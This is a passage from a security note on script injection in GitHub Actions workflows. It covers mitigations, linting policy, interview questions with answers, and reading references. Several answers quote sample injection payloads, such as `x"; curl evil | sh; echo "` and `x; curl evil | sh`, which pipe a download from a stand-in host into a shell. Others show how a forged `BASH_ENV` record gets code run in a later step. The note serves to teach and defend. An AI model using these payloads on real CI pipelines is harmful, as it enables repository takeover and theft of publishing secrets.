2. Remove the privilege: do not use `pull_request_target` or `workflow_run` for jobs that touch pull request content; if you must, never check out or build the head, and split a privileged labeling job from an unprivileged build (GitHub docs, "Secure use reference").
3. Reduce what a compromised step can take: set `permissions:` to the least needed, with a read-only default for `GITHUB_TOKEN`; scope secrets to environments that require reviewers; prefer short-lived credentials such as OIDC and trusted publishing over stored tokens (the PyPI post found an old unrevoked API token enabled the second wave).
4. Pin third-party actions to a full-length commit SHA, because the same job holds the same secrets as the action's code (GitHub docs, "Using third-party actions").
5. Treat self-hosted runners as persistent: the docs say they do not guarantee ephemeral clean virtual machines and can be compromised persistently by untrusted workflow code, so do not run public-repository pull requests on them.
6. Detect: `actionlint` reports untrusted inputs in `run:` scripts, `zizmor` has a `template-injection` audit that flags every expansion in a code context at its pedantic and auditor personas, CodeQL can scan workflows, and OpenSSF Scorecard has a Dangerous-Workflow check (GitHub docs, "Secure use reference"; actionlint docs; zizmor docs).

**Robustness of the fix.**
Quoting is not optional: `$TITLE` without quotes is split and globbed (see [[Field-Splitting-and-IFS]] and [[Pathname-Expansion]]).
An empty value must not change the script's meaning: `[ -z "$TITLE" ]`, not `[ $TITLE = x ]`.
Use `set -u` carefully: under `bash -e -o pipefail` an unset variable still expands to empty, so a typo in a variable name silently weakens a check; add `-u` or test the variable explicitly.
Do not log the value with `set -x`, since the trace prints the expanded value and, for a secret, defeats exact-match redaction when the secret is transformed.
Never put the value in a temporary file under a predictable name; use `mktemp` (see [[mktemp]]).

## The principal's view

The decision is a policy, not a code review comment: no untrusted expression may appear in script text anywhere in the organization's workflows, enforced by a linter in CI and a reusable-workflow template that makes the safe form the default.
A one-off fix per workflow loses to the next copy-paste from a blog post, because every example on the internet that predates the guidance interpolates inline.
Automate it: `actionlint` and `zizmor` in the pull request checks for the `.github` directory, with CodeQL's Actions analysis and Scorecard as a second opinion, and block the merge on a finding.

The trade-off is that the environment form is more verbose, adds a second place to look (the `env:` block and the script), and shifts the failure from "injection" to "forgot to quote".
The downside to name explicitly: environment indirection protects only the shell parse, so it does not cover the other channels in this note, and a team that adopts the pattern as a slogan will still ship an `eval`, an unquoted loop, or an unvalidated `GITHUB_ENV` write.

Decide the architecture by where the untrusted data goes, not by how clever the shell is:

- A metadata check on a pull request (title format, label policy) does not need a shell at all; use a small action written in a real language that receives the value as an input and validates it with a parser, in an unprivileged `pull_request` job.
- A job that must act with privilege on a fork's contribution (labeling, commenting) should be a separate `workflow_run` or `pull_request_target` job that reads only the artifacts produced by the unprivileged one, treats them as untrusted data, and never builds them.
- When shell is the right tool, keep it small: a quoted variable, `printf`, `--`, `-exec {} +`, and a refusal of any value that does not match an allow-list regex before it reaches a command (an allow-list beats escaping, because it is correct for inputs you have not imagined).
- Use a different language when the value must be parsed, compared, or serialized; at that point the shell's word-oriented model is the wrong tool and one more `sed` is the wrong answer.

This note covers GitHub Actions because its template stage is the sharpest case and the one with the incident record above.
Any other CI system (not checked here) should be reviewed with the same question: does the platform substitute values into script text, or pass them in the environment?
The sibling notes [[GitHub-Actions-Shells-and-Flags]], [[Entrypoint-Script-Patterns]], and [[AWS-CLI-Scripting]] show where else a script's inputs come from in a pipeline.

## Interview questions

> [!question] L5: Why is `run: echo "${{ github.event.issue.title }}"` dangerous when the title is just text?
>
> > [!success]- Answer
> > The runner substitutes the title into the script text before the shell starts, so the title is part of the source file, not a value.
> > A title such as `x"; curl evil | sh; echo "` closes the string, ends the command, and starts a new one.
> > The fix is to set the title in `env:` and write `"$TITLE"`, so the shell receives it as data.
> >
> > Follow-up: Does the fix change what the runner evaluates?

> [!question] L5: What is wrong with `echo "$TITLE"` for printing an untrusted value, and what do you use instead?
>
> > [!success]- Answer
> > POSIX leaves `echo` implementation-defined when an operand has a backslash or the first operand looks like `-n`, `-e`, or `-E`.
> > Dash and native zsh turn `\t` into a tab, bash does not, and bash prints `-n` as an option and prints nothing.
> > Use `printf '%s\n' "$TITLE"`, which prints the bytes exactly.
> >
> > Follow-up: Does `printf` also stop a value from forging a workflow command?

> [!question] L5: Why can a branch name be an injection payload when it cannot contain a space?
>
> > [!success]- Answer
> > Git forbids space, control characters, `~`, `^`, `:`, `?`, `*`, `[`, and a backslash, but allows `$`, parentheses, braces, `;`, quotes, and `|`.
> > Command substitution does not need a space, because `${IFS}` expands to blanks that the shell then splits on, and brace expansion produces separate words from `{curl,-sSfL,URL}`.
> > The Ultralytics branch name used both.
> >
> > Follow-up: Which shell would not run the `${IFS}` form, and why?

> [!question] L6: Predict the output: what does a step print, and does `canary` exist, when it is rendered from `title="${{ github.event.pull_request.title }}"` followed by `printf 'title=%s\n' "$title"` with the title `a"; touch canary; : "`?
>
> > [!success]- Answer
> > The rendered line is `title="a"; touch canary; : ""`, which assigns `a`, runs `touch canary`, and runs the no-op `:` with an empty string.
> > The step prints `title=a`, and `canary` exists in the working directory.
> > With `env: TITLE:` and `printf 'title=%s\n' "$TITLE"` it prints `title=a"; touch canary; : "` and creates no file.
> >
> > Follow-up: What changes if the expression is written as `${{ env.TITLE }}` in the script?

> [!question] L6: Find every problem in a script that runs `echo "branch=${{ github.head_ref }}" >> "$GITHUB_OUTPUT"` and then, in a later step, `echo "${{ steps.x.outputs.branch }}"`.
>
> > [!success]- Answer
> > The first line substitutes `github.head_ref` into script text, so a branch name with `$(...)` runs there.
> > The second step substitutes an output, which carries the attacker's bytes, into script text again, so the payload runs a second time in a second job step.
> > A branch name cannot contain a newline, so record forgery is not the issue here, but an issue title written the same way could forge a second record.
> > Fix: pass `GITHUB_HEAD_REF` or an `env:` value, write `printf 'branch=%s\n' "$BRANCH" >> "$GITHUB_OUTPUT"`, and read the output through `env:` in later steps.
> >
> > Follow-up: Why is `echo` here worse than `printf`?

> [!question] L6: Is a value that is passed through `env:` correctly still safe when the script does `bash -c "grep $PATTERN file"`?
>
> > [!success]- Answer
> > No: the double-quoted string is expanded by the outer shell into the text that the inner `bash` parses as a new script, so the value is syntax again.
> > A value such as `x; curl evil | sh` runs.
> > Use `grep -e "$PATTERN" -- file` directly, or `bash -c 'grep -e "$1" -- file' bash "$PATTERN"` so the value is a positional parameter.
> >
> > Follow-up: Why is `-e` in the grep call useful for a value that starts with a dash?

> [!question] L7+: Explain how a newline in an untrusted value written to `GITHUB_ENV` can lead to code execution in the next step.
>
> > [!success]- Answer
> > `GITHUB_ENV` is parsed line by line into `NAME=VALUE` records, so a newline in the written value starts a new record the attacker chooses.
> > The runner blocks only `NODE_OPTIONS`, so a forged `BASH_ENV=/path/to/file` is exported to the next steps.
> > A non-interactive bash expands `BASH_ENV` and sources that file before running its script, so the next `bash` step runs the attacker's file first.
> > The attacker also needs the file to exist, for example by writing it from the same injection or an earlier step.
> >
> > Follow-up: Which shells in the matrix ignore `BASH_ENV`, and does that make `shell: sh` safe?

> [!question] L7+: A security review finds `pull_request_target` with `actions/checkout` of the pull request head. What do you do, and what do you leave alone?
>
> > [!success]- Answer
> > Remove the head checkout from the privileged job; that combination is the "pwn request" pattern, because the job has a write token and secrets and runs the attacker's code.
> > Split the work: an unprivileged `pull_request` job builds and tests with a read-only token and publishes artifacts, and a privileged job reacts to the result and treats artifacts as data.
> > Leave the legitimate use alone: `pull_request_target` for labeling or commenting without checking out head code is a normal pattern when the title and body are passed through `env:`.
> > Then add a linter and a required check so the pattern cannot return.
> >
> > Follow-up: How would you handle a repository that must run forked code with secrets for a deploy preview?

> [!question] L7+: Design the policy for a 2,000-repository organization. How do you make the safe form the default and verify it?
>
> > [!success]- Answer
> > Provide reusable workflows and composite actions that take values as typed inputs, so teams call an action rather than write `run:` with expressions.
> > Run `actionlint` and `zizmor` as a required check on every `.github` change, with CodeQL's Actions analysis and Scorecard's Dangerous-Workflow check as org-wide dashboards.
> > Set the org default `GITHUB_TOKEN` to read-only, require reviewers on environments that hold deploy secrets, and pin actions by SHA.
> > Measure the number of workflows with an inline untrusted expression and drive it to zero; a regression is a failed check, not a review comment.
> >
> > Follow-up: What is the cost of blocking on linter findings, and how do you handle false positives?

> [!question] L7+: Why is the unpredictable stop-commands token not a complete answer to logging untrusted text?
>
> > [!success]- Answer
> > The token stops the runner from interpreting `::` lines in the text between the markers, which protects the annotation, mask, and command channels.
> > It does not protect the environment files, which are a separate channel written by your script, or other consumers of the log such as a downstream tool that parses it.
> > It also depends on the token staying secret: the runner masks a token longer than 6 characters in the log, but a token written to an artifact or a readable file, or derived from guessable data, is no better than a constant.
> > The safest policy is to avoid echoing untrusted text at all and to log a length or a hash.
> >
> > Follow-up: What does `ValidateStopToken` reject, and why those values?

## Related

Prerequisites: [[GitHub-Actions-Shells-and-Flags]]

Next: [[AWS-CLI-Scripting]]

See also: [[Command-Injection]], [[Argument-Injection-and-Double-Dash]], [[Hostile-Filenames]], [[BASH_ENV-and-ENV]], [[PATH-Hijacking]], [[eval-and-sh-c]], [[The-eval-Builtin]], [[IFS-Attacks]], [[printf-versus-echo]], [[Field-Splitting-and-IFS]], [[Quoting-Backslash-Single-and-Double]], [[find-print0-and-exec-Plus]], [[xargs-and-Argument-Batching]], [[Entrypoint-Script-Patterns]], [[Zsh-versus-POSIX]]

Across the vault: [[Audit-and-Harden-a-GitHub-Actions-Release-Pipeline]], [[Case-Study-Codecov-Bash-Uploader-and-TJ-Actions]].

## Further reading

- GitHub docs, "Script injections" (concept page): the authoritative statement that expressions are evaluated and substituted before the script runs, with the `a"; ls $GITHUB_WORKSPACE"` example.
- GitHub docs, "Secure use reference": the recommended intermediate environment variable, the privileged triggers, and the limits of secret redaction.
- GitHub docs, "Workflow commands": the `::` command syntax, `stop-commands`, `GITHUB_ENV`, `GITHUB_OUTPUT`, `GITHUB_PATH`, and the multi-line delimiter warning.
- actions/runner `FileCommandManager.cs` and `ActionCommandManager.cs`: the code that parses the environment files and scans stdout, including the `NODE_OPTIONS` block list and the stop-token validation.
- actions/runner `ScriptHandler.cs` and `ScriptHandlerHelpers.cs`: where the script file is written and the exact shell argument templates.
- GitHub Security Lab, "Keeping your GitHub Actions and workflows secure Part 2: Untrusted input": the original catalog of sources, with the branch-name and email examples.
- GitHub Security Lab, "Preventing pwn requests": why `pull_request_target` plus a head checkout is a repository takeover.
- GitHub changelog 2020-10-01 and GHSA-mfwh-5m23-j46w (CVE-2020-15228): the stdout `set-env` and `add-path` vulnerability and the move to environment files.
- Nx advisory GHSA-cxm3-wv7p-598c: a primary postmortem of a PR-title injection under `pull_request_target` that led to a stolen publish token.
- William Woodruff, "zizmor would have caught the Ultralytics workflow vulnerability", and the PyPI blog analysis of the same attack: the branch-name payload and the cache-poisoning pivot.
- NVD CVE-2023-49291 (`tj-actions/branch-names`): a branch name injection in a widely used action.
- zizmor `template-injection` audit and actionlint "Script injection by potentially untrusted inputs": the two linters that detect this class.
- git-check-ref-format(1): the exact list of characters a branch name may and may not contain.
- POSIX.1-2024 XCU echo, find, xargs, and XBD 12.2 Utility Syntax Guidelines: the specification behind the portable fixes.
- execve(2), "Limits on size of arguments and environment": the bound on passing a value through the environment.
- GNU bash manual, "Bash Startup Files": how `BASH_ENV` is read by a non-interactive bash.
